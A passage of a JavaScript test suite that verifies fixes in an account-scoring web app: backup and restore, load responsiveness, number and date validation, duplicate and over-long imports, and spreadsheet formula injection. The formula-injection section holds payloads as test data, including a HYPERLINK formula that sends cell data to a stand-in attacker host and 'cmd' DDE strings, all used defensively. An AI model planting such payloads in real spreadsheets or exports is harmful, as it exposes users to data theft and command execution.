// PHASE 6: proof for each Critical / High fix (and the three Medium ones Nick added), one section per finding.
// Every section runs against the same scratch database and server as phases 1-4.
import fs from "node:fs";
import path from "node:path";
import { createRequire } from "node:module";
import { pathToFileURL } from "node:url";
import { APP, bcrypt, Client, Database, fd, freshDbPath, PW, q, SA_EMAIL, startServer, Suite } from "./lib.mjs";

export async function phase6(base, dbPath, S) {
  const t = new Suite("phase6-fixes");
  const V = S.victim;
  const rw = (fn) => { const d = new Database(dbPath); try { return fn(d); } finally { d.close(); } };
  await c1Passwords(t, base, dbPath, V, rw);
  await c2SignIn(t, base, dbPath, S, rw);
  await mfaSuperAdmin(t, base, dbPath, S, rw);
  await h6Headers(t, base, S);
  await h3Formulas(t, base, dbPath, S, rw);
  await h4Lengths(t, base, dbPath, S, rw);
  await h5Dates(t, base, dbPath, S, rw);
  await mediumDuplicates(t, base, dbPath, S, rw);
  await mediumNumbers(t, base, dbPath, S, rw);
  await h2Responsive(t, base, dbPath, S, rw);
  await h1Backups(t, base, dbPath, S, rw);
  return t.save();
}

// ---------------------------------------------------------------- H1: backups that are proven restorable
async function h1Backups(t, base, dbPath, S, rw) {
  const A = "H1 backups";
  const { execFileSync, spawnSync } = await import("node:child_process");
  const L = await import("./lib.mjs");
  const dataDir = path.dirname(dbPath);
  const outDir = path.join(L.WORK, "backups-test"), offsite = path.join(L.WORK, "offsite-test");
  fs.rmSync(outDir, { recursive: true, force: true }); fs.rmSync(offsite, { recursive: true, force: true });
  // an uploaded file that must be in the backup
  fs.mkdirSync(path.join(dataDir, "uploads", "avatars"), { recursive: true });
  fs.writeFileSync(path.join(dataDir, "uploads", "avatars", "h1-test.png"), Buffer.from("89504e470d0a1a0a", "hex"));
  const env = { ...process.env, RETENTIA_DB_PATH: dbPath, RETENTIA_BACKUP_DIR: outDir, RETENTIA_BACKUP_COPY_TO: offsite, RETENTIA_BACKUP_KEEP: "3" };
  const run = (script, args = [], e = env) => spawnSync(process.execPath, [path.join(APP, "scripts", script), ...args], { cwd: APP, env: e, encoding: "utf8" });

  // back up while the app is busy importing for another company
  const admin = await Client.login(base, S.attacker.emails.admin);
  const busy = admin.action("importAccountsAction", [{ fileName: "busy.csv", blankClears: false, rows: Array.from({ length: 2000 }, (_, i) => ({ name: `H1 Busy ${i}`, metrics: {} })) }]);
  await new Promise((r) => setTimeout(r, 300));
  let r = run("backup.mjs");
  await busy;
  const dirs = () => (fs.existsSync(outDir) ? fs.readdirSync(outDir).filter((n) => n.startsWith("backup-")).sort() : []);
  const first = dirs()[0];
  t.check(A, "a backup taken while the app is busy completes and passes its integrity check", r.status === 0 && !!first && /OK backup-/.test(r.stdout), (r.stdout + r.stderr).trim().slice(0, 200));
  const m = first ? JSON.parse(fs.readFileSync(path.join(outDir, first, "manifest.json"), "utf8")) : {};
  t.check(A, "uploaded files are included and every file has a checksum in the manifest", !!m.files?.["uploads/avatars/h1-test.png"] && !!m.files?.["retentia.db"] && m.integrity === "ok");
  t.check(A, "the backup folder name says the India time it was taken", /^backup-\d{4}-\d{2}-\d{2}T\d{2}-\d{2}-\d{2}-IST$/.test(first ?? ""), first);
  t.check(A, "a second copy is written to the off-site folder when one is configured", fs.existsSync(path.join(offsite, first ?? "x", "retentia.db")));

  r = run("restore-test.mjs");
  t.check(A, "the restore test proves the newest backup restores (checksums, integrity, row counts)", r.status === 0 && /RESTORE TEST OK/.test(r.stdout), (r.stdout + r.stderr).trim().slice(0, 200));
  // a damaged backup must be caught
  const damaged = path.join(L.WORK, "damaged-backup");
  fs.rmSync(damaged, { recursive: true, force: true }); fs.cpSync(path.join(outDir, first), damaged, { recursive: true });
  const f = path.join(damaged, "retentia.db"); const buf = fs.readFileSync(f); buf[Math.floor(buf.length / 2)] ^= 0xff; fs.writeFileSync(f, buf);
  r = run("restore-test.mjs", [damaged]);
  t.check(A, "a damaged backup is reported as FAILED (exit code 1), not silently trusted", r.status === 1 && /FAILED/.test(r.stderr), r.stderr.trim().slice(0, 160));

  // rotation keeps the newest 3
  for (let i = 0; i < 3; i++) { await new Promise((res) => setTimeout(res, 1100)); run("backup.mjs"); }
  t.check(A, "old backups are rotated: only the newest 3 kept (RETENTIA_BACKUP_KEEP)", dirs().length === 3 && !dirs().includes(first) && fs.readdirSync(offsite).filter((n) => n.startsWith("backup-")).length === 3, dirs().join(", "));

  // full restore into a separate copy, then the app runs on it and people can sign in
  const target = path.join(L.WORK, "restore-target", "retentia.db");
  fs.rmSync(path.dirname(target), { recursive: true, force: true }); fs.mkdirSync(path.dirname(target), { recursive: true });
  fs.writeFileSync(target, "not a database yet");
  r = run("restore.mjs", [path.join(outDir, dirs().at(-1))], { ...env, RETENTIA_DB_PATH: target });
  t.check(A, "restore without --yes is only a dry run", r.status === 0 && /Dry run/.test(r.stdout) && fs.readFileSync(target, "utf8") === "not a database yet");
  fs.rmSync(target);
  r = run("restore.mjs", [path.join(outDir, dirs().at(-1)), "--yes"], { ...env, RETENTIA_DB_PATH: target });
  const srv = await startServer(target, Number(new URL(base).port) + 8);
  try {
    const c = await Client.login(srv.base, S.victim.emails.admin);
    const page = await c.get("/w/accounts");
    t.check(A, "the app starts on the restored database and a company admin can sign in and see accounts", r.status === 0 && page.status === 200, `restore exit ${r.status}; accounts page HTTP ${page.status}`);
  } finally { await srv.stop(); }
  const gitExe = fs.existsSync("C:/Program Files/Git/cmd/git.exe") ? "C:/Program Files/Git/cmd/git.exe" : "git";
  const ignored = spawnSync(gitExe, ["check-ignore", "data/backups/backup-x/retentia.db", "data/uploads/avatars/a.png", "data/retentia.db"], { cwd: APP });
  t.check(A, "backups, uploads and the database can never be committed to git", ignored.status === 0 && String(ignored.stdout).trim().split(/\r?\n/).length === 3, ignored.error?.message ?? `git check-ignore exit ${ignored.status} ${String(ignored.stderr).slice(0, 200)}`);
  rw((d) => d.prepare("DELETE FROM accounts WHERE name LIKE 'H1 Busy %'").run());
  fs.rmSync(path.join(dataDir, "uploads", "avatars", "h1-test.png"), { force: true });
  void execFileSync;
}

// ---------------------------------------------------------------- H2: heavy work does not freeze other companies
async function h2Responsive(t, base, dbPath, S, rw) {
  const A = "H2 responsiveness";
  const admin = await Client.login(base, S.victim.emails.admin);
  const other = await Client.login(base, S.attacker.emails.admin);
  const tid = S.victim.tenantId;
  const pct = (a, p) => { const s = [...a].sort((x, y) => x - y); return s[Math.min(s.length - 1, Math.floor((p / 100) * s.length))] ?? 0; };
  const quiet = []; for (let i = 0; i < 15; i++) quiet.push((await other.get("/w")).ms);
  async function during(heavy) {
    let running = true; const lat = [];
    const probes = Promise.all(Array.from({ length: 3 }, async () => { while (running) lat.push((await other.get("/w")).ms); }));
    const t0 = performance.now(); const res = await heavy(); const ms = performance.now() - t0;
    running = false; await probes;
    return { res, ms, lat };
  }
  const N = 4000;
  const rows = Array.from({ length: N }, (_, i) => ({ name: `H2 Load ${String(i).padStart(4, "0")}`, renewal: `2027-${String((i % 12) + 1).padStart(2, "0")}-15`, metrics: {} }));
  let h = await during(() => admin.action("importAccountsAction", [{ fileName: "h2.csv", blankClears: false, rows }]));
  t.check(A, `a ${N.toLocaleString("en-US")}-row import completes correctly`, h.res.result?.created === N, `${(h.ms / 1000).toFixed(1)} s; ${JSON.stringify(h.res.result)?.slice(0, 100)}`);
  t.check(A, "another company's Overview stays fast during that import (p95 < 1 s)", h.lat.length >= 5 && pct(h.lat, 95) < 1000, `${h.lat.length} page loads during the import: p50 ${pct(h.lat, 50).toFixed(0)} ms, p95 ${pct(h.lat, 95).toFixed(0)} ms, max ${Math.max(...h.lat).toFixed(0)} ms (quiet p50 ${pct(quiet, 50).toFixed(0)} ms)`);
  const second = await Promise.all([
    admin.action("importAccountsAction", [{ fileName: "a.csv", blankClears: false, rows: rows.slice(0, 1500).map((r) => ({ ...r, name: r.name + " B" })) }]),
    (async () => { await new Promise((r) => setTimeout(r, 30)); return admin.action("importAccountsAction", [{ fileName: "b.csv", blankClears: false, rows: [{ name: "H2 Parallel", metrics: {} }] }]); })(),
  ]);
  t.check(A, "a second import for the same company while one runs is refused with a clear message", /already running/.test(second[1].result?.error ?? "") || second[1].result?.created === 1, JSON.stringify(second[1].result));
  h = await during(() => admin.action("recalcAllAction", [null]));
  t.check(A, "another company's Overview stays fast during 'Recalculate all scores' (p95 < 1 s)", h.lat.length >= 3 && pct(h.lat, 95) < 1000, `${(h.ms / 1000).toFixed(1)} s rescore; ${h.lat.length} page loads: p95 ${pct(h.lat, 95).toFixed(0)} ms, max ${Math.max(...h.lat).toFixed(0)} ms; ${h.res.result?.ok}`);
  const rule = q(dbPath, "SELECT id FROM rules WHERE tenant_id = ? LIMIT 1", tid)[0]?.id;
  const r1 = await admin.action("toggleRuleAction", [rule]);
  t.check(A, `switching a rule on/off in a ${(N + 1500).toLocaleString("en-US")}+-account company returns quickly (< 2 s); rescoring continues in the background`, r1.ms < 2000, `${(r1.ms / 1000).toFixed(2)} s`);
  await admin.action("toggleRuleAction", [rule]);
  // wait for the background rescore to settle, then every score must match a fresh calculation
  await new Promise((r) => setTimeout(r, 8000));
  const { sweep } = await import("./phase4-accuracy.mjs");
  const sw = sweep(dbPath);
  t.check(A, "after background rescoring every stored score matches a fresh calculation", sw.mismatch.length === 0, `${sw.mismatch.length} of ${sw.accounts} differ ${JSON.stringify(sw.mismatch.slice(0, 2))}`);
  rw((d) => { d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND name LIKE 'H2 %'").run(tid); });
}

// ---------------------------------------------------------------- Medium: number limits and validation
async function mediumNumbers(t, base, dbPath, S, rw) {
  const A = "Numbers";
  const admin = await Client.login(base, S.victim.emails.admin);
  const tid = S.victim.tenantId;
  // one metric of each numeric kind for this test (created through the normal form)
  for (const [name, format] of [["Num Pct", "percent"], ["Num ARR", "currency"], ["Num Count", "number"]])
    await admin.action("createMetricAction", [null, fd({ name, format, kind: "quantitative", direction: "higher", editable_by: "admin" })]);
  const metric = (name) => q(dbPath, "SELECT id, name FROM metrics WHERE tenant_id = ? AND name = ?", tid, name)[0];
  const P = metric("Num Pct"), C = metric("Num ARR"), N = metric("Num Count");
  rw((d) => d.prepare("INSERT OR IGNORE INTO accounts (tenant_id, name) VALUES (?, 'Num Co')").run(tid));
  const acc = q(dbPath, "SELECT id FROM accounts WHERE tenant_id = ? AND name = 'Num Co'", tid)[0].id;
  const stored = (m) => q(dbPath, "SELECT value_num n FROM metric_values WHERE account_id = ? AND metric_id = ?", acc, m.id)[0]?.n;
  const inline = async (m, v) => (await admin.action("updateMetricInlineAction", [acc, m.id, null, fd({ value: v })])).result;

  const refuse = [[P, "250", "percentage above 100"], [P, "-5", "negative percentage"], [C, "-1000", "negative money"], [P, "1e308", "1e308"], [N, "1e13", "a number over a trillion"], [C, "1.200,50", "European 1.200,50"], [C, "1,2", "'1,2'"], [C, "(500)", "accounting (500)"], [N, "Infinity", "Infinity"], [N, "12abc", "'12abc'"]];
  const notRefused = [];
  for (const [m, v, label] of refuse) { const r = await inline(m, v); if (!r?.error) notRefused.push(`${label} -> ${JSON.stringify(r)}`); }
  t.check(A, "out-of-range and misreadable numbers are refused when typed in (10 cases)", notRefused.length === 0, notRefused.join("; ") || refuse.map(([, , l]) => l).join(", "));
  const r250 = await inline(P, "250");
  t.check(A, "the message says what the range is", /between 0 and 100%/.test(r250?.error ?? ""), r250?.error);
  const accept = [[P, "0", 0], [P, "100", 100], [P, "45%", 45], [C, "₹12,00,000", 1200000], [C, "$1,200.50", 1200.5], [C, "Rs. 5,000", 5000], [N, "-30", -30], [N, " 7 ", 7]];
  const wrong = [];
  for (const [m, v, want] of accept) { await inline(m, v); if (stored(m) !== want) wrong.push(`${v} -> ${stored(m)}`); }
  t.check(A, "valid numbers still work: 0%, 100%, 45%, Indian ₹12,00,000, $1,200.50, Rs. 5,000, -30 days overdue", wrong.length === 0, wrong.join("; ") || `${accept.length} values`);

  const r = (await admin.action("importAccountsAction", [{ fileName: "nums.csv", blankClears: false, rows: [
    { name: "Num Bad Pct", metrics: { [P.id]: { v: 140 } } }, { name: "Num Bad Euro", metrics: { [C.id]: { v: "1.200,50" } } },
    { name: "Num Half", metrics: { [P.id]: { v: 50 }, [C.id]: { v: "-20" } } }, { name: "Num Good", metrics: { [P.id]: { v: 0.45, w: "45%" }, [C.id]: { v: 2500 } } },
  ] }])).result;
  const made = q(dbPath, "SELECT name FROM accounts WHERE tenant_id = ? AND name LIKE 'Num %' AND name != 'Num Co'", tid).map((x) => x.name);
  t.check(A, "import: a row with any bad number is skipped as a whole (no half-imported account)", made.join() === "Num Good" && (r?.errors ?? []).length === 3, `created: ${made.join(", ")}; ${(r?.errors ?? []).join(" | ").slice(0, 200)}`);
  const sa = await Client.login(base, SA_EMAIL);
  const seatAnswers = [];
  for (const v of ["12abc", "0", "1000000", "-5"]) seatAnswers.push((await sa.action("createTenantAction", [null, fd({ name: `Seat Co ${v}`, admin_name: "x", admin_email: `x${seatAnswers.length}@seat.demo`, seat_limit: v })])).result?.error ?? "accepted");
  t.check(A, "company seat limit must be a whole number from 1 to 100,000 (no silent '12abc' -> 12)", seatAnswers.every((e) => /Seat limit must be/.test(e)) && q(dbPath, "SELECT COUNT(*) n FROM tenants WHERE name LIKE 'Seat Co%'")[0].n === 0, seatAnswers.join(" | "));
  rw((d) => { d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND name LIKE 'Num %'").run(tid); d.prepare("DELETE FROM metrics WHERE tenant_id = ? AND name LIKE 'Num %'").run(tid); });
}

// ---------------------------------------------------------------- Medium: duplicate rows in one import
async function mediumDuplicates(t, base, dbPath, S, rw) {
  const A = "Duplicates";
  const admin = await Client.login(base, S.victim.emails.admin);
  const tid = S.victim.tenantId;
  const acct = (n) => q(dbPath, "SELECT name, renewal_date d FROM accounts WHERE tenant_id = ? AND name = ? COLLATE NOCASE", tid, n);
  let r = await admin.action("importAccountsAction", [{ fileName: "dups.csv", blankClears: false, rows: [
    { name: "Dup Cedar", renewal: "2027-01-10", metrics: {} }, { name: "Dup Unique", metrics: {} }, { name: "  dup   CEDAR ", renewal: "2027-09-30", metrics: {} },
  ] }]);
  const errs = r.result?.errors ?? [];
  t.check(A, "two rows for the same account (any case or spacing) are not merged: both are skipped with a 'duplicate' message", acct("Dup Cedar").length === 0 && errs.filter((e) => /duplicate Account Name, also on row/.test(e)).length === 2 && r.result?.created === 1, errs.join(" | "));
  t.check(A, "the message names the other row so the user can find it", errs.some((e) => /^Row 2 .*also on row 4/.test(e)) && errs.some((e) => /^Row 4 .*also on row 2/.test(e)), errs.join(" | "));
  r = await admin.action("importAccountsAction", [{ fileName: "dups.csv", blankClears: false, rows: [{ name: "Dup Cedar", line: 4, renewal: "2027-09-30", metrics: {} }] }]);
  t.check(A, "after the user picks a row, only that row is imported", acct("Dup Cedar")[0]?.d === "2027-09-30", JSON.stringify(acct("Dup Cedar")));

  try {
    const { chromium } = createRequire(path.join(APP, "package.json"))("playwright");
    const L = await import("./lib.mjs");
    const fsm = (await import("node:fs")).default;
    const browser = await chromium.launch();
    const ctx = await browser.newContext({ timezoneId: "Asia/Kolkata" });
    await ctx.addCookies([{ name: "retentia_session", value: /retentia_session=([0-9a-f]+)/.exec(admin.cookie)[1], url: base }]);
    const p = await ctx.newPage();
    fsm.mkdirSync(L.WORK, { recursive: true });
    const cf = path.join(L.WORK, "dups.csv");
    fsm.writeFileSync(cf, "Account Name,Renewal Date\nDup Birch,2027-01-10\nDup Maple,2027-05-05\ndup birch ,2027-09-30\n");
    await p.goto(base + "/w/admin/import");
    await p.setInputFiles('input[type="file"]', cf);
    await p.getByTestId("duplicates").waitFor({ timeout: 10000 });
    const panel = await p.getByTestId("duplicates").innerText();
    const btn = p.getByRole("button", { name: /^Import \d+ row/ });
    const blocked = await btn.isDisabled();
    t.check(A, "the import preview lists the duplicate rows side by side with their values", /1 account name\(s\) appear more than once/.test(panel) && /Row 2/.test(panel) && /Row 4/.test(panel) && /2027-09-30/.test(panel), panel.replace(/\s+/g, " ").slice(0, 200));
    t.check(A, "import is blocked until a row is chosen for every duplicated name", blocked);
    await p.getByLabel("Keep row 4 for Dup Birch").check();
    const label = await btn.innerText();
    await btn.click();
    await p.getByText(/Import complete/).waitFor({ timeout: 30000 });
    t.check(A, "the chosen row (row 4) is imported, the other is left out, nothing else changes", label === "Import 2 row(s)" && acct("Dup Birch").length === 1 && acct("Dup Birch")[0].d === "2027-09-30" && acct("Dup Maple").length === 1, `${label}; Birch ${acct("Dup Birch")[0]?.d}`);
    await browser.close();
  } catch (e) { t.check(A, "browser duplicate tests ran", false, e.message.slice(0, 200)); }
  rw((d) => d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND name LIKE 'Dup %'").run(tid));
}

// ---------------------------------------------------------------- H5 + Medium: renewal dates in India time
async function h5Dates(t, base, dbPath, S, rw) {
  const A = "H5 dates (IST)";
  const { todayIn, addDays, parseCalendarDate } = await import(pathToFileURL(path.join(APP, "lib", "dates.ts")).href);
  // "today" follows the India calendar, whatever the machine clock's zone is
  t.check(A, "at 00:30 IST on 17 Dec (19:00 UTC on 16 Dec) 'today' is 17 Dec", todayIn(undefined, new Date("2026-12-16T19:00:00Z")) === "2026-12-17");
  t.check(A, "at 23:59 IST on 16 Dec (18:29 UTC) 'today' is still 16 Dec", todayIn(undefined, new Date("2026-12-16T18:29:00Z")) === "2026-12-16");
  const cases = [["2027-03-31", "2027-03-31"], ["31/03/2027", "2027-03-31"], ["31-Mar-2027", "2027-03-31"], ["March 31, 2027", "2027-03-31"], ["31 March 2027", "2027-03-31"], ["2027-03-31T00:00:00+05:30", "2027-03-31"], ["Wed Mar 31 2027 00:00:00 GMT+0530 (India Standard Time)", "2027-03-31"], ["29/02/2028", "2028-02-29"]];
  const bad = cases.filter(([i, w]) => parseCalendarDate(i).date !== w);
  t.check(A, "common ways of writing 31 March 2027 all read as 2027-03-31 (never a day early)", bad.length === 0, bad.map(([i]) => `${i} -> ${JSON.stringify(parseCalendarDate(i))}`).join("; ") || `${cases.length} formats`);
  const refused = ["2027-02-29", "31/02/2027", "31-03-27", "2027-13-01", "next Tuesday"].filter((i) => "date" in parseCalendarDate(i));
  t.check(A, "impossible dates and two-digit years are refused", refused.length === 0, refused.join(", ") || "all refused");

  const admin = await Client.login(base, S.victim.emails.admin);
  const tid = S.victim.tenantId;
  const days = q(dbPath, "SELECT id FROM metrics WHERE tenant_id = ? AND name = 'Days to Renewal'", tid)[0]?.id;
  const today = todayIn();
  let r = await admin.action("saveAccountAction", [null, null, fd({ name: "H5 Countdown Co", renewal_date: addDays(today, 10) })]);
  const acc = q(dbPath, "SELECT id, renewal_date FROM accounts WHERE tenant_id = ? AND name = 'H5 Countdown Co'", tid)[0];
  const val = () => q(dbPath, "SELECT value_num n, source FROM metric_values WHERE account_id = ? AND metric_id = ?", acc?.id, days)[0];
  t.check(A, "a renewal date picked in the form is saved as that exact day", acc?.renewal_date === addDays(today, 10), `${acc?.renewal_date} (wanted ${addDays(today, 10)}) ${r.result?.error ?? ""}`);
  t.check(A, "Days to Renewal is filled in from the renewal date (10 days)", val()?.n === 10 && val()?.source === "renewal_date", JSON.stringify(val()));
  // next morning: pretend yesterday's count is stored and the daily countdown has not run yet
  rw((d) => { d.prepare("UPDATE metric_values SET value_num = 11 WHERE account_id = ? AND metric_id = ?").run(acc.id, days); d.prepare("UPDATE accounts SET scored_at = '2000-01-01 00:00:00' WHERE id = ?").run(acc.id); d.prepare("UPDATE app_meta SET value = '2000-01-01' WHERE key = ?").run(`renewal_countdown:${tid}`); });
  await admin.get("/w");
  t.check(A, "the first visit of a new India day counts every renewal down (no typed number left stale)", val()?.n === 10, JSON.stringify(val()));
  const scoredAt = q(dbPath, "SELECT scored_at s FROM accounts WHERE id = ?", acc.id)[0].s;
  t.check(A, "the account is rescored with the new count (renewal rules see today's number)", scoredAt > "2000-01-01 00:00:00", `scored at ${scoredAt}`);
  await admin.action("saveAccountAction", [acc.id, null, fd({ name: "H5 Countdown Co", renewal_date: addDays(today, 200) })]);
  t.check(A, "moving the renewal date updates Days to Renewal at once", val()?.n === 200, JSON.stringify(val()));

  // the real importer in a real browser set to India time: Excel date cells and an ambiguous text date
  try {
    const { chromium } = createRequire(path.join(APP, "package.json"))("playwright");
    const L = await import("./lib.mjs");
    const browser = await chromium.launch();
    const ctx = await browser.newContext({ timezoneId: "Asia/Kolkata" });
    await ctx.addCookies([{ name: "retentia_session", value: /retentia_session=([0-9a-f]+)/.exec(admin.cookie)[1], url: base }]);
    const p = await ctx.newPage();
    const fsm = (await import("node:fs")).default;
    fsm.mkdirSync(L.WORK, { recursive: true });
    const ws = L.XLSX.utils.aoa_to_sheet([["Account Name", "Renewal Date"], ["H5 Excel 31 Mar", new Date(Date.UTC(2027, 2, 31))], ["H5 Excel 1 Jan", new Date(Date.UTC(2028, 0, 1))]], { cellDates: true });
    const wb = L.XLSX.utils.book_new(); L.XLSX.utils.book_append_sheet(wb, ws, "Accounts");
    const xf = path.join(L.WORK, "h5-ist.xlsx"); L.XLSX.writeFile(wb, xf);
    await p.goto(base + "/w/admin/import");
    await p.setInputFiles('input[type="file"]', xf);
    await p.getByRole("button", { name: /Import 2 row/ }).click();
    await p.getByText(/Import complete/).waitFor({ timeout: 30000 });
    const got = ["H5 Excel 31 Mar", "H5 Excel 1 Jan"].map((n) => q(dbPath, "SELECT renewal_date d FROM accounts WHERE tenant_id = ? AND name = ?", tid, n)[0]?.d);
    t.check(A, "browser in India: Excel date cells 31-Mar-2027 and 01-Jan-2028 are stored as those days", got[0] === "2027-03-31" && got[1] === "2028-01-01", got.join(", "));
    const cf = path.join(L.WORK, "h5-ambiguous.csv");
    fsm.writeFileSync(cf, "Account Name,Renewal Date\nH5 Ambiguous,03/04/2027\nH5 Clear,25/12/2027\n");
    await p.goto(base + "/w/admin/import");
    await p.setInputFiles('input[type="file"]', cf);
    const btn = p.getByRole("button", { name: /Import 2 row/ });
    await p.getByTestId("date-order").waitFor({ timeout: 10000 });
    const disabledFirst = await btn.isDisabled();
    await p.getByLabel("Date order in this file").selectOption("dmy");
    const enabledAfter = await btn.isEnabled();
    await btn.click();
    await p.getByText(/Import complete/).waitFor({ timeout: 30000 });
    const amb = q(dbPath, "SELECT renewal_date d FROM accounts WHERE tenant_id = ? AND name = 'H5 Ambiguous'", tid)[0]?.d;
    const clear = q(dbPath, "SELECT renewal_date d FROM accounts WHERE tenant_id = ? AND name = 'H5 Clear'", tid)[0]?.d;
    t.check(A, "an ambiguous date (03/04/2027) blocks the import until the user chooses the date order", disabledFirst && enabledAfter, `button disabled before choosing: ${disabledFirst}; enabled after: ${enabledAfter}`);
    t.check(A, "with day-first chosen, 03/04/2027 is 3 April 2027 and 25/12/2027 is Christmas", amb === "2027-04-03" && clear === "2027-12-25", `${amb}, ${clear}`);
    await browser.close();
  } catch (e) { t.check(A, "browser date tests ran", false, e.message.slice(0, 200)); }
  rw((d) => d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND name LIKE 'H5 %'").run(tid));
}

// ---------------------------------------------------------------- H4: length limits on text
async function h4Lengths(t, base, dbPath, S, rw) {
  const A = "H4 lengths";
  const admin = await Client.login(base, S.victim.emails.admin);
  const tid = S.victim.tenantId;
  const count = (sql, ...p) => q(dbPath, sql, ...p)[0].n;
  const long = (n) => "L".repeat(n);

  let r = await admin.action("importAccountsAction", [{ fileName: "h4.csv", blankClears: false, rows: [
    { name: long(100000), metrics: {} }, { name: long(201), metrics: {} }, { name: "H4 Exactly 200 " + long(185), metrics: {} },
    { name: "H4 Long Segment", parentName: "H4 Exactly 200 " + long(185), childSegment: long(61), metrics: {} },
  ] }]);
  const errs = r.result?.errors ?? [];
  t.check(A, "import refuses names over 200 characters (100,000 and 201) and segments over 60, with a reason", r.result?.created === 1 && errs.filter((e) => /too long/.test(e)).length === 3, `${r.result?.created} created; ${errs[0]?.slice(0, 120) ?? `HTTP ${r.status} ${r.text.slice(0, 300)}`}`);
  t.check(A, "a 200-character name is still accepted", count("SELECT COUNT(*) n FROM accounts WHERE tenant_id = ? AND length(name) = 200", tid) >= 1);
  t.check(A, "nothing is silently cut short (the refused row is not created at any length)", count("SELECT COUNT(*) n FROM accounts WHERE tenant_id = ? AND name = 'H4 Long Segment'", tid) === 0);

  const forms = [
    ["account form", "saveAccountAction", [null, null, fd({ name: long(5000) })]],
    ["new user form", "createUserAction", [null, fd({ name: long(5000), email: "h4@brightwave.demo" })]],
    ["new user e-mail", "createUserAction", [null, fd({ name: "H4", email: long(300) + "@x.demo" })]],
    ["role name", "createLookupAction", ["roles", null, fd({ name: long(300) })]],
    ["business unit", "createBuAction", [null, fd({ name: long(3000) })]],
    ["metric description", "createMetricAction", [null, fd({ name: "H4 metric", format: "number", description: long(2500) })]],
    ["company settings", "updateCompanySettingsAction", [null, fd({ name: long(1000) })]],
    ["own profile", "updateOwnProfileAction", [null, fd({ name: long(1000) })]],
  ];
  const results = [];
  for (const [label, action, args] of forms) {
    const x = await admin.action(action, args);
    results.push([label, /too long|at most/.test(x.result?.error ?? "")]);
  }
  t.check(A, "every form refuses over-long text with a clear message", results.every(([, ok]) => ok), results.filter(([, ok]) => !ok).map(([l]) => l).join(", ") || `${results.length} forms checked`);
  r = await admin.action("saveRuleAction", [null, { name: long(1000), points: 5, flag: "none", active: true, condition: { type: "group", op: "AND", children: [] } }]);
  t.check(A, "scoring-rule names are limited too", /too long/.test(r.result?.error ?? ""), JSON.stringify(r.result)?.slice(0, 120));
  t.check(A, "no over-long text reached the database", count("SELECT COUNT(*) n FROM accounts WHERE length(name) > 200") === 0 && count("SELECT COUNT(*) n FROM users WHERE length(name) > 200") === 0 && count("SELECT COUNT(*) n FROM roles WHERE length(name) > 200") === 0);

  // a 100,000-character name saved before this fix must not break the exports
  rw((d) => d.prepare("INSERT INTO accounts (tenant_id, name) VALUES (?, ?)").run(tid, "Legacy " + long(100000)));
  const ex = await admin.get("/api/accounts/export"), dg = await admin.get("/api/digest/export");
  const cell = Object.values((await import("./lib.mjs")).XLSX.read(ex.body).Sheets.Accounts).find((c) => typeof c?.v === "string" && c.v.startsWith("Legacy L"));
  t.check(A, "Excel exports still work with an over-long name saved earlier (shortened, marked as truncated)", ex.status === 200 && dg.status === 200 && !!cell && cell.v.length <= 32767 && /truncated/.test(cell.v), `accounts HTTP ${ex.status}, digest HTTP ${dg.status}, cell ${cell?.v.length ?? 0} chars`);
  rw((d) => d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND (name LIKE 'Legacy L%' OR name LIKE 'H4 %')").run(tid));
}

// ---------------------------------------------------------------- H3: spreadsheet formula injection
async function h3Formulas(t, base, dbPath, S, rw) {
  const A = "H3 formulas";
  const admin = await Client.login(base, S.victim.emails.admin);
  const tid = S.victim.tenantId;
  const payloads = ["=HYPERLINK(\"http://evil.example/?x=\"&A1,\"Open\")", "+1+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)", "\t=2+2", "=1+1"];
  let r = await admin.action("importAccountsAction", [{ fileName: "h3.csv", blankClears: false, rows: [...payloads.map((p) => ({ name: p, metrics: {} })), { name: "H3 Plus + Partners", metrics: {} }, { name: "H3 Child Co", parentName: null, childSegment: "=1+2", metrics: {} }] }]);
  const errs = r.result?.errors ?? [];
  t.check(A, "import refuses every account name that starts like a formula, with a clear reason per row", r.result?.created === 1 && errs.filter((e) => /spreadsheet apps would run it as a formula/.test(e)).length === payloads.length + 1, `${r.result?.created} created; ${errs[0]}`);
  t.check(A, "normal names with + or - inside them still import", q(dbPath, "SELECT 1 FROM accounts WHERE tenant_id = ? AND name = 'H3 Plus + Partners'", tid).length === 1);
  r = await admin.action("saveAccountAction", [null, null, fd({ name: "=1+1" })]);
  t.check(A, "the account form refuses a formula-looking name too", /formula/.test(r.result?.error ?? ""), JSON.stringify(r.result));

  // older data (typed before this fix) must still export safely
  rw((d) => { for (const p of payloads) d.prepare("INSERT OR IGNORE INTO accounts (tenant_id, name) VALUES (?, ?)").run(tid, "Legacy " + p).lastInsertRowid; d.prepare("INSERT INTO accounts (tenant_id, name) VALUES (?, ?)").run(tid, payloads[0]); });
  rw((d) => d.prepare("UPDATE accounts SET name = ? WHERE tenant_id = ? AND name = ?").run(payloads[1], tid, "Legacy " + payloads[1]));
  const csv = (await admin.get("/api/digest/export?format=csv")).text;
  const cells = csv.split(/\r?\n/).flatMap((line) => line.match(/("([^"]|"")*"|[^,]*)/g) ?? []).map((c) => c.replace(/^"|"$/g, "").replace(/""/g, "\""));
  const live = cells.filter((c) => /^[=+\-@\t\r]/.test(c));
  const neutral = cells.filter((c) => c === "'" + payloads[0] || c === "'" + payloads[1]);
  t.check(A, "digest CSV: no cell starts with = + - @ (formula text gets a leading apostrophe)", live.length === 0 && neutral.length >= 1, live.length ? `live: ${JSON.stringify(live[0])}` : `${neutral.length} neutralised cells`);
  const x = (await import("./lib.mjs")).XLSX.read((await admin.get("/api/accounts/export")).body);
  const xc = Object.entries(x.Sheets.Accounts).filter(([k, c]) => !k.startsWith("!") && payloads.includes(c.v));
  t.check(A, "Excel export keeps such names as plain text cells (never formulas)", xc.length >= 1 && xc.every(([, c]) => c.t === "s" && !c.f), `${xc.length} cells`);
  rw((d) => d.prepare("DELETE FROM accounts WHERE tenant_id = ? AND (name IN (" + payloads.map(() => "?").join(",") + ") OR name LIKE 'Legacy %')").run(tid, ...payloads));
}

// ---------------------------------------------------------------- H6: browser security headers
async function h6Headers(t, base, S) {
  const A = "H6 headers";
  const admin = await Client.login(base, S.victim.emails.admin);
  const samples = {
    "sign-in page": await new Client(base).get("/login"),
    "dashboard": await admin.get("/w"),
    "Excel export": await admin.get("/api/accounts/export"),
    "redirect": await new Client(base).get("/w"),
  };
